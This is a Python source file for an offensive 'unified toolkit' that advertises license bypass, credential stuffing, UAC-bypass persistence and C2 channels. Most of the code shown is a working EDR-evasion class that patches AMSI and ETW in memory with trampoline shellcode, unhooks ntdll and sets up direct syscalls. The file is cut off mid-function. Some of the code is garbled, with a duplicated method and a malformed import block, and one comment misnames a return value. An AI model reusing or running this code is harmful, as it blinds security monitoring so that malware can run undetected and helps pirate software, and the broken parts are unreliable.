#!/usr/bin/env python3
"""
UNIFIED TOOLKIT - Enterprise-Grade Security Framework

This master script combines the power of all your specialized tools into a single,
modular, extensible framework with advanced features:

CORE FEATURES:
- universal_license_bypass.py: For active bypass, memory patching, and interception.
- universal_app_analyzer.py: For in-depth analysis, blueprinting, and AI insights.
- enhanced_license_scanner.py: For targeted web and file license key scanning.

ADVANCED FEATURES:
- Modular Plugin System: Auto-discovery and registration of plugins
- Persistence Engine: UAC bypass + scheduled tasks for post-exploitation
- EDR Evasion: AMSI/ETW bypass, obfuscation, stealth mode
- AI Payload Generator: Donut shellcode + fileless execution
- Interactive TUI: Rich dashboard for live operations
- Exploit-DB Integration: CVE auto-mapping and exploit correlation
- C2 Channels: DNS/HTTPS covert communication
- MITRE ATT&CK: Automated mapping and professional reporting
"""

import argparse
import sys
import os
import time
import re
import asyncio
import urllib.parse
import json
import importlib.util
import ctypes
import base64
import subprocess
import random
import atexit
import struct
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Any, Optional
from collections import defaultdict

# Graceful colorama fallback
try:
    from colorama import Fore, Style, init
    init(autoreset=True)
    COLORAMA_AVAILABLE = True
except ImportError:
    COLORAMA_AVAILABLE = False
    # Create fallback classes
    class _NoColor:
        def __getattr__(self, name):
            return ''
    Fore = Style = _NoColor()
    def init(*args, **kwargs):
        pass

# Try to import rich for interactive visualization
try:
    from rich.console import Console
    from rich.table import Table
    from rich.panel import Panel
    from rich.progress import Progress, SpinnerColumn, TextColumn
    from rich.tree import Tree
    from rich.markdown import Markdown
    RICH_AVAILABLE = True
except ImportError:
    RICH_AVAILABLE = False

# Ensure the script can find the other modules
sys.path.append(os.path.dirname(__file__))

# --- NEW: Add enhancements directory to sys.path globally ---
enhancements_path = Path(__file__).parent / "enhancements"
if enhancements_path.exists() and str(enhancements_path) not in sys.path:
    # Add the parent directory of 'enhancements' to the path
    # This allows imports like 'from enhancements.bypass_modules.blueprint_codereader import ...'
    # assuming the script is run from the 'realtools' directory.
    # A more robust way would be to set PYTHONPATH, but this works for this structure.
    # The parent of 'enhancements' is the directory containing it.
    # If 'enhancements' is at the root of the project, its parent is the project root.
    # This ensures that Python can find the 'enhancements' package.
    sys.path.insert(0, str(enhancements_path))

# Import core/essential modules
try:
    from universal_license_bypass import UniversalLicenseBypass
    UNIVERSAL_LICENSE_BYPASS_AVAILABLE = True
except ImportError as e:
    UNIVERSAL_LICENSE_BYPASS_AVAILABLE = False
    # Add a fallback for the KMSActivator which is a key feature
    try:
        from universal_license_bypass import KMSActivator
        UNIVERSAL_LICENSE_BYPASS_AVAILABLE = True
    except ImportError:
        KMSActivator = None
    print(f"{Fore.YELLOW}[!] universal_license_bypass not available: {e}{Style.RESET_ALL}")

try:
    from universal_app_analyzer import UniversalAppAnalyzer
    try:
        from universal_app_analyzer import main as analyzer_main
    except ImportError:
        # Fallback if main doesn't exist
        analyzer_main = None
    UNIVERSAL_APP_ANALYZER_AVAILABLE = True
except ImportError as e:
    UNIVERSAL_APP_ANALYZER_AVAILABLE = False
    UniversalAppAnalyzer = None
    analyzer_main = None
    print(f"{Fore.YELLOW}[!] universal_app_analyzer not available: {e}{Style.RESET_ALL}")

# --- NEW: Import other key modules ---
try:
    from master_bypass_controller import MasterBypassController
    MASTER_CONTROLLER_AVAILABLE = True
except ImportError:
    MASTER_CONTROLLER_AVAILABLE = False

try:
    from gentle_bypass_controller import GentleBypassController
except ImportError:
    GentleBypassController = None

try:
    from enhanced_license_scanner import EnhancedLicenseScanner
    ENHANCED_LICENSE_SCANNER_AVAILABLE = True
except ImportError:
    ENHANCED_LICENSE_SCANNER_AVAILABLE = False
    EnhancedLicenseScanner = None

try:
    from enhanced_vendor_bypasses import EnhancedVendorBypasses
    VENDOR_BYPASS_AVAILABLE = True
except ImportError:
    VENDOR_BYPASS_AVAILABLE = False

try:
    from blueprint_codereader import BlueprintReader, CodeTransformer
    BLUEPRINT_READER_AVAILABLE = True
except ImportError:
    BLUEPRINT_READER_AVAILABLE = False
    BlueprintReader = CodeTransformer = None

try:
    from tamper_detection_engine import TamperDetectionEngine
    TAMPER_DETECTION_AVAILABLE = True
except ImportError:
    TAMPER_DETECTION_AVAILABLE = False
    TamperDetectionEngine = None

try:
    from web_vulnerability_scanner import main as web_vuln_main
    WEB_VULN_SCANNER_AVAILABLE = True
except ImportError:
    WEB_VULN_SCANNER_AVAILABLE = False
    web_vuln_main = None

try:
    from social_media_scraper import SocialMediaScraper
    SOCIAL_MEDIA_SCRAPER_AVAILABLE = True
except ImportError as e:
    SOCIAL_MEDIA_SCRAPER_AVAILABLE = False
    SocialMediaScraper = None
    print(f"{Fore.YELLOW}[!] social_media_scraper not available: {e}{Style.RESET_ALL}")

try:
    from credential_stuffer import credential_stuff
    CREDENTIAL_STUFFER_AVAILABLE = True
except ImportError:
    CREDENTIAL_STUFFER_AVAILABLE = False

try:
    from credential_stuffer import credential_stuff
    CREDENTIAL_STUFFER_AVAILABLE = True
except ImportError:
    CREDENTIAL_STUFFER_AVAILABLE = False
    credential_stuff = None

try:
    from EDREvasion import EDREvasion
except (ImportError, ModuleNotFoundError):
    CREDENTIAL_STUFFER_AVAILABLE = False
    credential_stuff = None
    from EDREvasion import EDREvasion as EDREvasion_Class
    EDREvasion = EDREvasion_Class
    EDR_AVAILABLE = True
except (ImportError, ModuleNotFoundError) as e:
    # Fallback class if EDREvasion is not found
    class EDREvasion:
        @staticmethod
        def enable_stealth_mode():
            print(f"{Fore.YELLOW}[!] EDREvasion module not found. Stealth mode is limited.{Style.RESET_ALL}")
            return False
    EDREvasion = None
    EDR_AVAILABLE = False
    print(f"{Fore.YELLOW}[!] EDREvasion module not available: {e}{Style.RESET_ALL}")

# --- NEW: Import consolidated crypto master ---
CRYPTO_MASTER_AVAILABLE = False
try:
    from crypto_master import run_crypto_master as crypto_main
    CRYPTO_MASTER_AVAILABLE = True
except Exception as e:
    # Do not crash on syntax/import errors in optional modules
    print(f"{Fore.YELLOW}[!] crypto_master module not available. Crypto features disabled. Error: {e}{Style.RESET_ALL}")

# --- NEW: Import consolidated license scanner ---
try:
    from drive_license_scanner import DriveLicenseScanner, scan_drive_licenses
    LICENSE_SCANNER_AVAILABLE = True
except ImportError as e:
    LICENSE_SCANNER_AVAILABLE = False
    # Do not crash on syntax/import errors in optional modules
    print(f"{Fore.YELLOW}[!] crypto_master module not available. Crypto features disabled. Error: {e}{Style.RESET_ALL}")

# Initialize Rich console if available
console = Console() if RICH_AVAILABLE else None

# --- PLUGIN SYSTEM ---
class PluginManager:
    """Manages plugin discovery, registration, and execution"""
    def __init__(self):
        self.plugins = {}
        self.commands = {}
        
    def load_plugins(self, plugin_dir: Path = None):
        """Auto-discover and load plugins from plugins/ directory and SET/ directory"""
        if plugin_dir is None:
            plugin_dir = Path(__file__).parent / "plugins"
        
        if not plugin_dir.exists():
            plugin_dir.mkdir(exist_ok=True)
            # Create example plugin
            self._create_example_plugin(plugin_dir)
        
        # Load from plugins/ directory
        for plugin_file in plugin_dir.glob("*.py"):
            if plugin_file.name.startswith("_"):
                continue
            
            try:
                spec = importlib.util.spec_from_file_location(plugin_file.stem, plugin_file)
                if spec is None or spec.loader is None:
                    continue
                    
                mod = importlib.util.module_from_spec(spec)
                spec.loader.exec_module(mod)
                
                # Register plugin if it has a register function
                # Store plugin for later registration when parser is created
                if hasattr(mod, "register"):
                    plugin_name = plugin_file.stem
                    self.plugins[plugin_name] = mod
                    
                    # Register command handlers
                    if hasattr(mod, "handle_command"):
                        self.commands[plugin_name] = mod.handle_command
                        
            except Exception as e:
                if RICH_AVAILABLE:
                    console.print(f"[red]✗[/red] Failed to load plugin {plugin_file.name}: {e}")
                else:
                    print(f"{Fore.RED}[-] Failed to load plugin {plugin_file.name}: {e}")
        
        # ALSO load from SET/ directory (for crypto_master, universal_license_bypass, etc.)
        set_dir = Path(__file__).parent
        # Files to explicitly try to load as plugins (they have register functions)
        known_plugins = ['crypto_master', 'universal_license_bypass']
        
        for plugin_file in set_dir.glob("*.py"):
            if plugin_file.name.startswith("_") or plugin_file.name == "TOOLKIT.py":
                continue
            
            plugin_name = plugin_file.stem
            should_load = plugin_name in known_plugins
            
            # Try to load the module
            if should_load:
                try:
                    spec = importlib.util.spec_from_file_location(plugin_name, plugin_file)
                    if spec is None or spec.loader is None:
                        continue
                    
                    mod = importlib.util.module_from_spec(spec)
                    spec.loader.exec_module(mod)
                    
                    if hasattr(mod, "register"):
                        # Don't overwrite if already loaded from plugins/
                        if plugin_name not in self.plugins:
                            self.plugins[plugin_name] = mod
                            if hasattr(mod, "handle_command"):
                                self.commands[plugin_name] = mod.handle_command
                            if not RICH_AVAILABLE:
                                print(f"{Fore.GREEN}[+] Loaded plugin from SET/: {plugin_name}{Style.RESET_ALL}")
                            
                except Exception as e:
                    print(f"{Fore.YELLOW}[!] Failed to load {plugin_file.name}: {e}{Style.RESET_ALL}")
    
    def register_plugins(self, parser_obj):
        """Register all loaded plugins with the argument parser"""
        for plugin_name, plugin_mod in self.plugins.items():
            try:
                if hasattr(plugin_mod, "register"):
                    # Call register with parser object
                    plugin_mod.register(parser_obj)
                    try:
                        if RICH_AVAILABLE:
                            try:
                                console.print(f"[green]✓[/green] Registered plugin: {plugin_name}")
                            except (UnicodeEncodeError, UnicodeError):
                                print(f"[+] Registered plugin: {plugin_name}")
                        else:
                            print(f"{Fore.GREEN}[+] Registered plugin: {plugin_name}{Style.RESET_ALL}")
                    except (UnicodeEncodeError, UnicodeError):
                        print(f"[+] Registered plugin: {plugin_name}")
            except Exception as e:
                if RICH_AVAILABLE:
                    console.print(f"[red]✗[/red] Failed to register plugin {plugin_name}: {e}")
                else:
                    print(f"{Fore.RED}[-] Failed to register plugin {plugin_name}: {e}")
    
    def _create_example_plugin(self, plugin_dir: Path):
        """Create example plugin template"""
        example_plugin = plugin_dir / "example_plugin.py"
        if not example_plugin.exists():
            example_content = '''"""
Example Plugin Template

This plugin demonstrates how to create a new command for the unified toolkit.
Drop your plugin files in the plugins/ directory and they will auto-load.
"""

def register(parser_obj):
    """Register command with the toolkit"""
    parser = parser_obj.subparsers.add_parser('example', help='Example plugin command')
    parser.add_argument('--arg', help='Example argument')
    parser.set_defaults(func=handle_example)

def handle_example(args):
    """Handle the example command"""
    print(f"Example plugin executed with arg: {args.arg}")
'''
            with open(example_plugin, 'w') as f:
                f.write(example_content)
    
    def execute_plugin_command(self, plugin_name: str, args):
        """Execute a plugin command"""
        if plugin_name in self.commands:
            return self.commands[plugin_name](args)
        elif plugin_name in self.plugins:
            if hasattr(self.plugins[plugin_name], 'handle_command'):
                return self.plugins[plugin_name].handle_command(args)
        return None

# Initialize plugin manager
plugin_manager = PluginManager()

# --- EDR EVASION LAYER ---
class EDREvasion:
    """AMSI, ETW, and Defender evasion techniques - Production Implementation with Trampoline"""
    """AMSI, ETW, and Defender evasion techniques"""
    
    _amsi_patched = False
    _etw_patched = False
    _stealth_active = False
    _amsi_backup: Optional[dict] = None
    _etw_backup: Optional[dict] = None
    
    @staticmethod
    def disable_amsi() -> bool:
        """
        Patches AmsiScanBuffer in amsi.dll to always return AMSI_RESULT_CLEAN (0x80070057).
        Uses trampoline technique for maximum stealth.
        This disables script scanning in PowerShell, WMI, JScript, VBScript, etc.
        Returns True on success.
        """
        if EDREvasion._amsi_patched:
            return True

        if os.name != "nt":
            return False
        
    def disable_amsi():
        """Disable AMSI (Antimalware Scan Interface)"""
        try:
            import ctypes.wintypes as w
            
            # Get kernel32 for GetProcAddress
            kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)
            
            # Load amsi.dll and get AmsiScanBuffer address
            amsi_handle = kernel32.GetModuleHandleA(b"amsi.dll")
            if not amsi_handle:
                amsi_handle = kernel32.LoadLibraryA(b"amsi.dll")
            if not amsi_handle:
                return False
            
            # Get function address using GetProcAddress
            AmsiScanBuffer = kernel32.GetProcAddress(amsi_handle, b"AmsiScanBuffer")
            if not AmsiScanBuffer:
                return False
            
            # Convert to c_void_p for pointer operations
            AmsiScanBuffer = ctypes.c_void_p(AmsiScanBuffer)
            
            # --- Step 1: Allocate trampoline ---
            PAGE_EXECUTE_READWRITE = 0x40
            MEM_COMMIT = 0x1000
            
            trampoline = kernel32.VirtualAlloc(
                0, 0x1000, MEM_COMMIT, PAGE_EXECUTE_READWRITE
            )
            if not trampoline:
                return False
            trampoline = ctypes.c_void_p(trampoline)
            
            # --- Step 2: Build shellcode: mov eax, 0x80070057; ret ---
            # AMSI_RESULT_CLEAN = 0x80070057
            shellcode = bytes([
                0xB8, 0x57, 0x00, 0x07, 0x80,   # mov eax, 0x80070057
                0xC3                            # ret
            ])
            ctypes.memmove(trampoline.value, shellcode, len(shellcode))
            
            # --- Step 3: Change protection of AmsiScanBuffer ---
            old_protect = w.DWORD()
            if not kernel32.VirtualProtect(
                AmsiScanBuffer, len(shellcode), PAGE_EXECUTE_READWRITE, ctypes.byref(old_protect)
            ):
                kernel32.VirtualFree(trampoline, 0, 0x8000)
                return False
            
            # --- Step 4: Write JMP to trampoline ---
            offset = trampoline.value - (AmsiScanBuffer.value + 5)
            jmp_patch = bytes([0xE9]) + offset.to_bytes(4, 'little', signed=True)
            
            # Backup original 5 bytes
            original = (ctypes.c_byte * 5).from_address(AmsiScanBuffer.value)
            backup = bytes(original)
            
            # Write JMP
            ctypes.memmove(AmsiScanBuffer.value, jmp_patch, len(jmp_patch))
            
            # --- Step 5: Store for restore ---
            EDREvasion._amsi_backup = {
                'address': AmsiScanBuffer,
                'original': backup,
                'trampoline': trampoline,
                'old_protect': old_protect.value
            }
            
            EDREvasion._amsi_patched = True
            return True
                
        except Exception as e:
            try:
                if 'Fore' in globals():
                    print(f"{Fore.RED}[!] AMSI bypass failed: {e}{Style.RESET_ALL}")
                else:
                    print(f"[!] AMSI bypass failed: {e}")
            except:
                pass
            return False
    
    @staticmethod
    def restore_amsi() -> bool:
        """Restores original AmsiScanBuffer bytes."""
        if not EDREvasion._amsi_backup:
            return False
        
        try:
            import ctypes.wintypes as w
            backup = EDREvasion._amsi_backup
            kernel32 = ctypes.WinDLL('kernel32')
            # Load AMSI DLL
            amsi = ctypes.windll.LoadLibrary("amsi.dll")
            
            # Restore protection
            old = w.DWORD()
            kernel32.VirtualProtect(
                backup['address'], 5, 0x40, ctypes.byref(old)
            )
            
            # Restore original bytes
            ctypes.memmove(backup['address'], backup['original'], 5)
            
            # Free trampoline
            kernel32.VirtualFree(backup['trampoline'], 0, 0x8000)
            
            EDREvasion._amsi_backup = None
            EDREvasion._amsi_patched = False
            return True
        except:
            return False
    
    @staticmethod
    def disable_amsi_full() -> bool:
        """Patches both AmsiScanBuffer and AmsiOpenSession."""
        success = 0
        try:
            amsi = ctypes.WinDLL('amsi')
            for func_name in ["AmsiScanBuffer", "AmsiOpenSession"]:
                try:
                    addr = getattr(amsi, func_name, None)
                    if addr and EDREvasion._patch_single_amsi(addr):
                        success += 1
                except:
                    continue
        except:
            pass
        return success > 0
    
    @staticmethod
    def _patch_single_amsi(addr) -> bool:
        """Helper to patch a single AMSI function."""
        if not addr:
            return False
        try:
            import ctypes.wintypes as w
            kernel32 = ctypes.WinDLL('kernel32')
            tramp = kernel32.VirtualAlloc(0, 0x1000, 0x3000, 0x40)
            if not tramp:
                return False
            shellcode = b"\xB8\x57\x00\x07\x80\xC3"
            ctypes.memmove(tramp, shellcode, len(shellcode))
            old = w.DWORD()
            kernel32.VirtualProtect(addr, 5, 0x40, ctypes.byref(old))
            offset = tramp - (addr + 5)
            jmp = bytes([0xE9]) + offset.to_bytes(4, 'little', signed=True)
            ctypes.memmove(addr, jmp, 5)
            return True
        except:
            return False
    
    @staticmethod
    def disable_etw() -> bool:
        """
        Patches EtwEventWrite in ntdll.dll to return immediately (success = 0).
        Uses trampoline technique for maximum stealth.
        This stops ALL ETW telemetry from the current process.
        Returns True on success, False otherwise.
        """
        if EDREvasion._etw_patched:
            return True

        if os.name != "nt":
            return False
        
        try:
            import ctypes.wintypes as w
            
            # Get kernel32 for GetProcAddress
            kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)
            
            # Load ntdll.dll and get EtwEventWrite address
            ntdll_handle = kernel32.GetModuleHandleA(b"ntdll.dll")
            if not ntdll_handle:
                return False
            
            # Get function address using GetProcAddress
            EtwEventWrite = kernel32.GetProcAddress(ntdll_handle, b"EtwEventWrite")
            if not EtwEventWrite:
                return False
            
            # Convert to c_void_p for pointer operations
            EtwEventWrite = ctypes.c_void_p(EtwEventWrite)
            
            # --- Step 1: Allocate executable memory for trampoline ---
            PAGE_EXECUTE_READWRITE = 0x40
            MEM_COMMIT = 0x1000
            
            trampoline = kernel32.VirtualAlloc(
                0, 0x1000, MEM_COMMIT, PAGE_EXECUTE_READWRITE
            )
            if not trampoline:
                return False
            trampoline = ctypes.c_void_p(trampoline)
            
            # --- Step 2: Build trampoline: mov rax, 0; ret ---
            # STATUS_SUCCESS = 0x00000000
            shellcode = bytes([
                0x48, 0xC7, 0xC0, 0x00, 0x00, 0x00, 0x00,  # mov rax, 0
                0xC3                                             # ret
            ])
            ctypes.memmove(trampoline.value, shellcode, len(shellcode))
            
            # --- Step 3: Change protection of EtwEventWrite to RW ---
            old_protect = w.DWORD()
            if not kernel32.VirtualProtect(
                EtwEventWrite, len(shellcode), PAGE_EXECUTE_READWRITE, ctypes.byref(old_protect)
            ):
                kernel32.VirtualFree(trampoline, 0, 0x8000)
                return False
            
            # --- Step 4: Write jump to trampoline ---
            # Use relative JMP: E9 [offset]
            offset = trampoline.value - (EtwEventWrite.value + 5)
            jmp_patch = bytes([0xE9]) + offset.to_bytes(4, 'little', signed=True)
            
            # Backup original bytes (for restore)
            original = (ctypes.c_byte * 5).from_address(EtwEventWrite.value)
            backup = bytes(original)
            
            # Write JMP
            ctypes.memmove(EtwEventWrite.value, jmp_patch, len(jmp_patch))
            
            # --- Step 5: Store backup for restore ---
            EDREvasion._etw_backup = {
                'address': EtwEventWrite,
                'original': backup,
                'trampoline': trampoline
            }
            
            EDREvasion._etw_patched = True
            return True
            
        except Exception as e:
            try:
                if 'Fore' in globals():
                    print(f"{Fore.RED}[!] ETW bypass failed: {e}{Style.RESET_ALL}")
                else:
                    print(f"[!] ETW bypass failed: {e}")
            except:
                pass
            return False
    
    @staticmethod
    def restore_etw() -> bool:
        """Restores original EtwEventWrite bytes."""
        if not EDREvasion._etw_backup:
            return False
        
        try:
            import ctypes.wintypes as w
            backup = EDREvasion._etw_backup
            kernel32 = ctypes.WinDLL('kernel32')
            
            old_protect = w.DWORD()
            kernel32.VirtualProtect(
                backup['address'], 5, 0x40, ctypes.byref(old_protect)
            )
            ctypes.memmove(backup['address'], backup['original'], 5)
            kernel32.VirtualFree(backup['trampoline'], 0, 0x8000)
            
            EDREvasion._etw_backup = None
            EDREvasion._etw_patched = False
            return True
        except:
            return False
    
    @staticmethod
    def disable_etw_full() -> bool:
        """Patches multiple ETW entry points for maximum stealth."""
        functions = [
            "EtwEventWrite",
            "EtwEventWriteTransfer",
            "EtwRegister",
            "EtwSendMessage"
        ]
        success = 0
        try:
            ntdll = ctypes.WinDLL('ntdll')
            for func in functions:
                try:
                    addr = getattr(ntdll, func, None)
                    if addr and EDREvasion._patch_single_etw(addr):
                        success += 1
                except:
                    continue
        except:
            pass
        return success > 0
    
    @staticmethod
    def _patch_single_etw(addr) -> bool:
        """Helper to patch a single ETW function."""
        if not addr:
            return False
        try:
            import ctypes.wintypes as w
            kernel32 = ctypes.WinDLL('kernel32')
            tramp = kernel32.VirtualAlloc(0, 0x1000, 0x3000, 0x40)
            if not tramp:
                return False
            shellcode = b"\x48\xC7\xC0\x00\x00\x00\x00\xC3"
            ctypes.memmove(tramp, shellcode, len(shellcode))
            old = w.DWORD()
            kernel32.VirtualProtect(addr, 5, 0x40, ctypes.byref(old))
            offset = tramp - (addr + 5)
            jmp = bytes([0xE9]) + offset.to_bytes(4, 'little', signed=True)
            ctypes.memmove(addr, jmp, 5)
            return True
        except:
            return False
    
    # ==================================================================
    # SYSCALL UNHOOKING - Reload clean ntdll.dll and rebuild syscall stubs
    # ==================================================================
    
    _clean_ntdll: Optional[int] = None
    _original_syscall_stubs: Dict[int, bytes] = {}
    
    @staticmethod
    def unhook_syscalls() -> bool:
        """
        Reloads a clean ntdll.dll from disk into memory and restores
        original syscall stubs in the current process.
        Returns True on success.
        """
        if os.name != "nt":
            return False
        
        try:
            import ctypes.wintypes as w
            kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)
            ntdll = ctypes.WinDLL('ntdll', use_last_error=True)
            
            # --- Step 1: Open clean ntdll.dll from System32 (not memory) ---
            system_root = os.environ.get('SystemRoot', r'C:\Windows')
            clean_path = os.path.join(system_root, 'System32', 'ntdll.dll')
            
            if not os.path.exists(clean_path):
                return False
            
            h_file = kernel32.CreateFileW(
                clean_path, 0x80000000, 1, None, 3, 0x80, None
            )
            if h_file == 0xFFFFFFFFFFFFFFFF:
                return False
            
            h_section = w.HANDLE()
            status = ntdll.NtCreateSection(
                ctypes.byref(h_section), 0xF001F, None, None, 0x4, 0x1000000, h_file
            )
            kernel32.CloseHandle(h_file)
            if status != 0:
                return False
            
            # --- Step 2: Map clean ntdll into memory ---
            clean_base = w.HANDLE()
            status = ntdll.NtMapViewOfSection(
                h_section, 0xFFFFFFFFFFFFFFFF, ctypes.byref(clean_base),
                0, 0, None, ctypes.byref(w.LARGE_INTEGER()), 0, 0, 0x4
            )
            kernel32.CloseHandle(h_section)
            if status != 0:
                return False
            
            EDREvasion._clean_ntdll = clean_base.value
            
            # --- Step 3: Parse PE headers to find .text section ---
            dos_header = (ctypes.c_byte * 64).from_address(clean_base.value)
            if dos_header[:2] != b'MZ':
                return False
            
            e_lfanew = struct.unpack('<I', dos_header[60:64])[0]
            nt_header = clean_base.value + e_lfanew
            
            # Signature + FileHeader
            signature = struct.unpack('<I', ctypes.string_at(nt_header, 4))[0]
            if signature != 0x4550:  # PE\0\0
                return False
            
            text_section = None
            section_offset = nt_header + 24 + 224  # after OptionalHeader
            for i in range(8):
                sec = (ctypes.c_byte * 40).from_address(section_offset + i*40)
                name = ctypes.string_at(sec, 8).rstrip(b'\x00')
                if name == b'.text':
                    text_section = {
                        'va': struct.unpack('<I', sec[12:16])[0],
                        'size': struct.unpack('<I', sec[16:20])[0],
                        'raw': struct.unpack('<I', sec[20:24])[0]
                    }
                    break
            
            if not text_section:
                return False
            
            # --- Step 4: Restore syscall stubs from clean .text ---
            text_start = clean_base.value + text_section['raw']
            text_bytes = (ctypes.c_byte * text_section['size']).from_address(text_start)
            
            # Scan for syscall pattern: mov eax, SYSID; mov r10, rcx; syscall; ret
            syscall_pattern = rb'\x0F\x05\xC3'  # syscall; ret
            hooked_count = 0
            
            current_ntdll = ctypes.windll.ntdll
            for name in dir(current_ntdll):
                try:
                    func = getattr(current_ntdll, name)
                    addr = ctypes.cast(func, ctypes.c_void_p).value
                    if not addr or addr < 0x7FFFFFFFFF:
                        continue
                    
                    # Read first 16 bytes
                    mem = (ctypes.c_byte * 16).from_address(addr)
                    bytes_read = bytes(mem)
                    
                    # Match syscall pattern
                    pos = bytes_read.find(syscall_pattern)
                    if pos == -1 or pos < 4:
                        continue
                    
                    # Extract syscall ID: mov eax, XXXX
                    if bytes_read[pos-5:pos-3] != b'\xB8':
                        continue
                    sys_id = struct.unpack('<I', bytes_read[pos-4:pos])[0]
                    
                    # Find in clean ntdll
                    clean_pos = text_bytes.find(bytes_read[:pos+3])
                    if clean_pos == -1:
                        continue
                    
                    clean_addr = text_start + clean_pos
                    clean_stub = (ctypes.c_byte * (pos+3)).from_address(clean_addr)
                    clean_bytes = bytes(clean_stub)
                    
                    # Restore in current process
                    old = w.DWORD()
                    kernel32.VirtualProtect(addr, len(clean_bytes), 0x40, ctypes.byref(old))
                    ctypes.memmove(addr, clean_bytes, len(clean_bytes))
                    
                    EDREvasion._original_syscall_stubs[addr] = clean_bytes
                    hooked_count += 1
                    
                except:
                    continue
            
            try:
                if 'Fore' in globals():
                    print(f"{Fore.GREEN}[+] Syscall unhooked: {hooked_count} functions restored{Style.RESET_ALL}")
                else:
                    print(f"[+] Syscall unhooked: {hooked_count} functions restored")
            except:
                pass
            
            return hooked_count > 0
            
        except Exception as e:
            try:
                if 'Fore' in globals():
                    print(f"{Fore.RED}[!] Syscall unhook failed: {e}{Style.RESET_ALL}")
                else:
                    print(f"[!] Syscall unhook failed: {e}")
            except:
                pass
            return False
    
    @staticmethod
    def restore_syscalls() -> bool:
        """Restores original hooked syscall stubs."""
        if not EDREvasion._original_syscall_stubs:
            return False
        
        try:
            import ctypes.wintypes as w
            kernel32 = ctypes.WinDLL('kernel32')
            restored = 0
            
            for addr, stub in EDREvasion._original_syscall_stubs.items():
                old = w.DWORD()
                kernel32.VirtualProtect(addr, len(stub), 0x40, ctypes.byref(old))
                ctypes.memmove(addr, stub, len(stub))
                restored += 1
            
            # Unmap clean ntdll
            if EDREvasion._clean_ntdll:
                ctypes.windll.ntdll.NtUnmapViewOfSection(0xFFFFFFFFFFFFFFFF, EDREvasion._clean_ntdll)
                EDREvasion._clean_ntdll = None
            
            EDREvasion._original_syscall_stubs.clear()
            return restored > 0
        except:
            return False
    
    # ==================================================================
    # DIRECT SYSCALLS - Resolve SSN at runtime and call via syscall
    # ==================================================================
    
    _syscall_cache: Dict[str, int] = {}
    _ntdll_base: Optional[int] = None
    
    @staticmethod
    def init_direct_syscalls() -> bool:
        """
        Parses ntdll.dll in memory to extract Syscall Service Numbers (SSN)
        and caches them for direct invocation.
        Returns True on success.
        """
        if os.name != "nt":
            return False
        
        try:
            import ctypes.wintypes as w
            kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)
            # Get ntdll.dll base address
            ntdll_handle = kernel32.GetModuleHandleW('ntdll.dll')
            if not ntdll_handle:
                return False
            base = ntdll_handle
            if not base:
                return False
            
            EDREvasion._ntdll_base = base
            
            # Parse PE to find .text
            dos = (ctypes.c_byte * 64).from_address(base)
            if dos[:2] != b'MZ':
                return False
            e_lfanew = struct.unpack('<I', dos[60:64])[0]
            nt = base + e_lfanew
            if struct.unpack('<I', ctypes.string_at(nt, 4))[0] != 0x4550:
                return False
            
            text_rva = 0
            text_size = 0
            sec_offset = nt + 24 + 224
            for i in range(8):
                sec = (ctypes.c_byte * 40).from_address(sec_offset + i*40)
                name = ctypes.string_at(sec, 8).rstrip(b'\x00')
                if name == b'.text':
                    text_rva = struct.unpack('<I', sec[12:16])[0]
                    text_size = struct.unpack('<I', sec[16:20])[0]
                    break
            
            if not text_rva:
                return False
            
            text_start = base + text_rva
            text_bytes = (ctypes.c_byte * text_size).from_address(text_start)
            
            # Scan for syscall pattern: 4C 8B D1 B8 ?? ?? 00 00 0F 05 C3
            import re
            pattern = rb'\x4C\x8B\xD1\xB8....\x0F\x05\xC3'
            matches = re.finditer(pattern, bytes(text_bytes))
            
            for m in matches:
                # Extract SSN from mov eax, SSN
                ssn = struct.unpack('<I', m.group(0)[4:8])[0]
                # Find function name by export table
                func_name = EDREvasion._get_func_name_by_ssn(base, ssn)
                if func_name and func_name.startswith('Nt'):
                    EDREvasion._syscall_cache[func_name] = ssn
            
            try:
                if 'Fore' in globals():
                    print(f"{Fore.GREEN}[+] Direct syscalls initialized: {len(EDREvasion._syscall_cache)} SSNs cached{Style.RESET_ALL}")
                else:
                    print(f"[+] Direct syscalls initialized: {len(EDREvasion._syscall_cache)} SSNs cached")
            except:
                pass
            
            return len(EDREvasion._syscall_cache) > 0
            
        except Exception as e:
            try:
                if 'Fore' in globals():
                    print(f"{Fore.RED}[!] Direct syscalls init failed: {e}{Style.RESET_ALL}")
                else:
                    print(f"[!] Direct syscalls init failed: {e}")
            except:
                pass
            return False
    
    @staticmethod
    def _get_func_name_by_ssn(base: int, ssn: int) -> Optional[str]:
        """Resolve function name from SSN via export table."""
        try:
            import ctypes.wintypes as w
            dos = (ctypes.c_byte * 64).from_address(base)
            e_lfanew = struct.unpack('<I', dos[60:64])[0]
            nt = base + e_lfanew
            export_rva = struct.unpack('<I', ctypes.string_at(nt + 0x78, 4))[0]
            if not export_rva:
                return None
            export_dir = base + export_rva
            
            name_rva = struct.unpack('<I', ctypes.string_at(export_dir + 0x20, 4))[0]
            ordinal_rva = struct.unpack('<I', ctypes.string_at(export_dir + 0x24, 4))[0]
            func_rva = struct.unpack('<I', ctypes.string_at(export_dir + 0x1C, 4))[0]
            count = struct.unpack('<I', ctypes.string_at(export_dir + 0x18, 4))[0]
            
            names = (ctypes.c_uint * count).from_address(base + name_rva)
            ordinals = (ctypes.c_ushort * count).from_address(base + ordinal_rva)
            funcs = (ctypes.c_uint * count).from_address(base + func_rva)
            
            for i in range(count):
                func_addr = base + funcs[i]
                stub = (ctypes.c_byte * 16).from_address(func_addr)
                if bytes(stub)[:4] == b'\x4C\x8B\xD1\xB8' and struct.unpack('<I', bytes(stub)[4:8])[0] == ssn:
                    name_addr = base + names[ordinals[i]]
                    name = ctypes.string_at(name_addr, 32).split(b'\x00')[0].decode('utf-8', errors='ignore')
                    return name
        except:
            pass
        return None
    
    @staticmethod
    def direct_syscall(syscall_name: str, *args) -> int:
        """
        Execute a direct syscall by name (e.g., 'NtAllocateVirtualMemory').
        Args must match the function's calling convention.
        Returns NTSTATUS.
        """
        if syscall_name not in EDREvasion._syscall_cache:
            raise ValueError(f"Syscall {syscall_name} not initialized")
        
        import ctypes.wintypes as w
        ssn = EDREvasion._syscall_cache[syscall_name]
        
        # Build inline assembly via ctypes
        code = bytearray([
            0x4C, 0x8B, 0xD1,              # mov r10, rcx
